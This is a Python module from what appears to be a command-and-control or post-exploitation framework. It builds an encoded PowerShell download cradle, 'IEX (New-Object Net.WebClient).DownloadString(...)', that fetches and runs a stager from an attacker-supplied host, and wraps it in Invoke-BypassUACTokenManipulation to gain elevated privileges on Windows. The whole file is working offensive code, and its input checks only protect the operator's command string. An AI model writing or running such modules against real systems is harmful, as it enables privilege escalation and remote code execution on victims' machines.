from simaptic.server.common import helpers
from simaptic.server.core.exceptions import ModuleValidationException
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

MAX_PORT = 65535


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        stager = params["Stager"].strip().lstrip("/")
        port = str(params["Port"]).strip()

        if not port.isascii() or not port.isdigit() or not 1 <= int(port) <= MAX_PORT:
            raise ModuleValidationException(f"Invalid port: {port}")
        # The stager is embedded in a single-quoted PowerShell string. Reject a '
        # that would close it early, and anything non-ASCII (PowerShell also
        # treats the curly quotes U+2018-U+201B as single-quote delimiters) or
        # non-printable (control characters land in the URL verbatim).
        if (
            not stager
            or "'" in stager
            or " " in stager
            or not stager.isascii()
            or not stager.isprintable()
        ):
            raise ModuleValidationException(f"Invalid stager: {params['Stager']}")

        base = helpers.normalize_http_host(params["Host"].strip().rstrip("/"))
        if base is None:
            raise ModuleValidationException(
                f"Host must be a hostname, IP, or http(s)://host with no port or path: {params['Host']}"
            )

        url = f"{base}:{port}/{stager}"
        cradle = f"IEX (New-Object Net.WebClient).DownloadString('{url}')"
        encoded_cradle = helpers.enc_powershell(cradle).decode("ascii")

        script_end = f'Invoke-BypassUACTokenManipulation -Arguments "-w 1 -enc {encoded_cradle}";`n"Invoke-BypassUACTokenManipulation completed!"'

        return context.finish(script_end)
